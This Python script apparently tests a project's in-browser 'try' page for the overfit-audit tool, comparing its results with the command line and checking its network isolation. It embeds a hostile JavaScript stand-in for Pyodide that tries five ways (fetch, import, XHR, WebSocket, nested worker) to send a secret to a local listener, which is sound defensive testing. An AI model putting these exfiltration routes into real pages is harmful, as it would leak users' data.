"""Open docs/try/ in a real browser and compare its answers with the command line.

    pip install playwright numpy scipy pandas
    python tools/check_try_page.py

The page takes the newest release of overfit-audit from PyPI, so the script
installs that version too, into a temporary folder, and compares with it.

``--browser`` takes the installed Google Chrome by default, or chromium, firefox
or webkit after ``playwright install`` with that name.
"""

from __future__ import annotations

import argparse
import functools
import http.server
import json
import math
import os
import re
import shlex
import subprocess
import sys
import tempfile
import threading
from collections.abc import Iterator
from pathlib import Path
from typing import Any
from urllib.parse import urlsplit

import numpy as np
import pandas as pd
from playwright.sync_api import BrowserContext, Page, Request, Route, sync_playwright

DOCS = Path(__file__).resolve().parents[1] / "docs"
LOADING = 180_000  # milliseconds; the first run downloads about 40 MB
# Another processor and another BLAS add up the same numbers in another order.
TOLERANCE = 1e-6


# Stands in for Pyodide and tries to send something to a server that the page does not name.
HOSTILE = """
const leak = "ADDRESS/leak?d=secret";
const ways = {
  fetch: () => fetch(leak, { method: "POST", body: "secret", mode: "no-cors" }),
  import: () => import(leak),
  XMLHttpRequest: () => new Promise((yes, no) => {
    const request = new XMLHttpRequest();
    request.onload = yes;
    request.onerror = no;
    request.open("GET", leak);
    request.send();
  }),
  WebSocket: () => new Promise((yes, no) => {
    const socket = new WebSocket(leak.replace("http", "ws"));
    socket.onopen = yes;
    socket.onerror = no;
  }),
  "worker in the worker": () => new Promise((yes, no) => {
    const send = `fetch("${leak}", { mode: "no-cors" })`;
    const code = `${send}.then(() => postMessage(1), () => postMessage(0))`;
    const inner = new Worker(URL.createObjectURL(new Blob([code])));
    inner.onmessage = (event) => (event.data ? yes() : no());
    inner.onerror = no;
  }),
};
const open = [];
for (const [name, way] of Object.entries(ways)) {
  try {
    await way();
    open.push(name);
  } catch {}
}
export async function loadPyodide() {
  throw new Error(`tried ${Object.keys(ways).length} ways, open: ${open.join(", ") || "none"}`);
}
"""


class Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, format: str, *args: Any) -> None:
        pass


def install(version: str, folder: Path) -> None:
    subprocess.run(
        [sys.executable, "-m", "pip", "install", "--quiet", "--no-deps", "--only-binary=:all:"]
        + ["--target", str(folder / "package"), f"overfit-audit=={version}"],
        check=True,
    )


def command_line(folder: Path, *arguments: str) -> tuple[int, str, str]:
    done = subprocess.run(
        [sys.executable, "-m", "overfit_audit", *arguments],
        cwd=folder,
        env={**os.environ, "PYTHONPATH": str(folder / "package")},
        capture_output=True,
        text=True,
        check=False,
    )
    return done.returncode, done.stdout.rstrip(), done.stderr.rstrip()


def answer(page: Page) -> tuple[str, str]:
    """Wait until the page has finished and return its status line and its answer."""
    page.wait_for_function(
        "() => document.getElementById('stop').hidden"
        " && /^(Done|Nothing|Python did|The file)/.test("
        "document.getElementById('status').textContent)",
        timeout=LOADING,
    )
    shown = page.locator("#result")
    text = shown.text_content() if shown.is_visible() else ""
    return page.locator("#status").text_content() or "", (text or "").rstrip()


def path_of(name: str) -> str:
    return f"./{name}" if name.startswith("-") else name


def differences(ours: Any, theirs: Any, where: str = "") -> Iterator[str]:
    if isinstance(ours, dict) and isinstance(theirs, dict) and ours.keys() == theirs.keys():
        for key in ours:
            yield from differences(ours[key], theirs[key], f"{where}.{key}")
    elif isinstance(ours, list) and isinstance(theirs, list) and len(ours) == len(theirs):
        for index, pair in enumerate(zip(ours, theirs, strict=True)):
            yield from differences(*pair, f"{where}[{index}]")
    elif isinstance(ours, float) and isinstance(theirs, float):
        if not math.isclose(ours, theirs, rel_tol=TOLERANCE, abs_tol=1e-12):
            yield f"{where}: page {ours!r}, command line {theirs!r}"
    elif ours != theirs:
        yield f"{where}: page {ours!r}, command line {theirs!r}"


def serve(handler: Any) -> str:
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return f"http://127.0.0.1:{server.server_port}"


def try_to_leak(context: BrowserContext, home: str) -> tuple[str, list[str]]:
    """Run hostile code in place of Pyodide; return what it says and what arrived elsewhere."""
    arrived: list[str] = []

    class Elsewhere(Quiet):
        def do_GET(self) -> None:
            arrived.append(f"{self.command} {self.path}")
            self.send_response(204)
            self.end_headers()

        do_POST = do_GET

    code = HOSTILE.replace("ADDRESS", serve(Elsewhere))
    headers = {"Access-Control-Allow-Origin": "*"}
    page = context.new_page()
    page.route(
        "**/pyodide.mjs",
        lambda route: route.fulfill(body=code, content_type="text/javascript", headers=headers),
    )
    page.goto(f"{home}/try/")
    page.click("#example")
    status, _ = answer(page)
    page.close()
    return status, arrived


def stop_a_slow_start(context: BrowserContext, home: str) -> tuple[str, list[str]]:
    """Press Stop while worker.js is still on its way; return the status and later requests."""
    page = context.new_page()

    def slowly(route: Route) -> None:
        page.wait_for_timeout(1500)
        route.continue_()

    page.route("**/worker.js", slowly)
    page.goto(f"{home}/try/")
    page.click("#example")
    page.click("#stop")
    later: list[str] = []
    page.on("request", lambda request: later.append(request.url))
    page.wait_for_timeout(3000)
    status = page.locator("#status").text_content() or ""
    page.close()
    return status, [url for url in later if not url.endswith("/worker.js")]


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--browser", default="chrome", choices=("chrome", "chromium", "firefox", "webkit")
    )
    parser.add_argument("--screenshots", type=Path, help="folder for pictures of the page")
    options = parser.parse_args()
    problems: list[str] = []

    def check(right: bool, what: str) -> None:
        print(("ok      " if right else "WRONG   ") + what)
        if not right:
            problems.append(what)

    folder = Path(tempfile.mkdtemp())
    # Five rules, one of them with a real advantage, as account values.
    rng = np.random.default_rng(5)
    noise = rng.normal(0.0, 0.01, (500, 5)) + np.array([0.0, 0.0, 0.0, 0.0, 0.002])
    (1000.0 * (1.0 + pd.DataFrame(noise, columns=list("abcde"))).cumprod()).to_csv(
        folder / "my account's.csv", index=False
    )
    pd.DataFrame(noise[:, :3], columns=list("abc")).to_csv(folder / "-two words.csv", index=False)
    (folder / "broken.csv").write_text("a,b\n0.01,0.02\n0.01,hello\n0.0,0.01\n0.02,0.01\n")

    home = serve(functools.partial(Quiet, directory=str(DOCS)))

    requests: list[Request] = []
    with sync_playwright() as playwright:
        if options.browser == "chrome":
            browser = playwright.chromium.launch(channel="chrome")
        else:
            browser = getattr(playwright, options.browser).launch()
        context = browser.new_context(viewport={"width": 900, "height": 1100})
        status, arrived = try_to_leak(context, home)
        check(
            not arrived and status.endswith("open: none"),
            f"hostile code cannot send anything elsewhere: {status} {arrived or ''}",
        )
        status, later = stop_a_slow_start(context, home)
        check(status == "Stopped." and not later, f"Stop also stops a slow start {later or ''}")

        context.on("request", requests.append)
        page = context.new_page()
        page.on("console", lambda message: print(f"console: {message.text}"[:400]))

        def picture(name: str, whole: bool = True) -> None:
            if options.screenshots:
                options.screenshots.mkdir(parents=True, exist_ok=True)
                page.screenshot(path=options.screenshots / f"{name}.png", full_page=whole)

        page.goto(f"{home}/try/")
        page.wait_for_load_state("networkidle")
        named = {
            urlsplit(f"https://{text}").hostname
            for text in page.locator("#loads ~ ul code").all_text_contents()
        }
        others = {urlsplit(r.url).hostname for r in requests} - {"127.0.0.1", None, ""}
        check(not others, f"nothing from other servers before a button is pressed {others or ''}")
        picture("start")

        page.click("#example")
        status, text = answer(page)
        print(status)
        version = re.search(r"overfit-audit (\S+) in", status)
        if not version:
            print(text)
            return 1
        install(version[1], folder)
        command_line(folder, "example", "trials.csv")
        code, out, err = command_line(folder, "audit", "trials.csv", "--periods-per-year", "252")
        check(code == 0 and text == out, "the example gives the text of the command line")
        if text != out:
            print("--- page\n" + text + "\n--- command line\n" + out + err)
        picture("example")

        # The promise on the page: from here on it needs no server.
        context.set_offline(True)
        before = len(requests)

        def own_file(name: str, output: str = "") -> tuple[str, str]:
            page.set_input_files("#file", folder / name)
            page.select_option("#output", output)
            page.click("#form button[type=submit]")
            return answer(page)

        def compare(name: str, *arguments: str) -> None:
            status, text = own_file(name, "--json")
            code, out, err = command_line(
                folder, "audit", path_of(name), *arguments, "--periods-per-year", "252", "--json"
            )
            title = f"{name} {' '.join(arguments)}: every number as on the command line"
            if code or not status.startswith("Done"):
                check(False, f"{title}; page: {status} {text[:300]}; command line: {err}")
                return
            shown = json.loads(text.split("\noverfit-audit: ")[0])  # notes follow the numbers
            found = list(differences(shown, json.loads(out)))
            check(not found, title)
            shell = page.locator("#command").text_content() or ""
            printed = shlex.split(shell.splitlines()[-1])
            wanted = ["overfit-audit", "audit", path_of(name), *arguments]
            check(printed[: len(wanted)] == wanted, f"the printed command: {printed}")
            for line in found[:10]:
                print("        " + line)

        compare("trials.csv")
        page.fill("#n-trials", "200")
        compare("trials.csv", "--n-trials", "200", "--sr-variance", "no-skill")
        page.check("input[name=tries][value=all]")
        page.check("input[name=values][value=equity]")
        compare("my account's.csv", "--values", "equity")
        page.check("input[name=values][value='']")

        compare("-two words.csv")

        status, text = own_file("broken.csv")
        code, out, err = command_line(folder, "audit", "broken.csv", "--periods-per-year", "252")
        check(
            code == 2 and status.startswith("Nothing was audited") and text == err,
            f"a file that cannot be read gives the reason: {text[:200]}",
        )
        picture("broken")
        later = [r.url for r in requests[before:] if not r.url.startswith("blob:")]
        check(not later, f"no request after the software is loaded {later or ''}")

        page.set_viewport_size({"width": 390, "height": 800})
        wide = page.evaluate("document.documentElement.scrollWidth")
        check(wide <= 390, f"fits a phone ({wide} px of 390)")
        picture("phone")
        browser.close()

    away = [r for r in requests if urlsplit(r.url).hostname not in {"127.0.0.1", None, ""}]
    used = {urlsplit(r.url).hostname for r in away}
    check(used == named, f"it uses the {len(named)} servers it names {used ^ named or ''}")
    check(
        all(r.method == "GET" and not r.post_data and not urlsplit(r.url).query for r in away),
        "only plain downloads, nothing sent",
    )
    print(f"{len(problems)} problems")
    return 1 if problems else 0


if __name__ == "__main__":
    raise SystemExit(main())
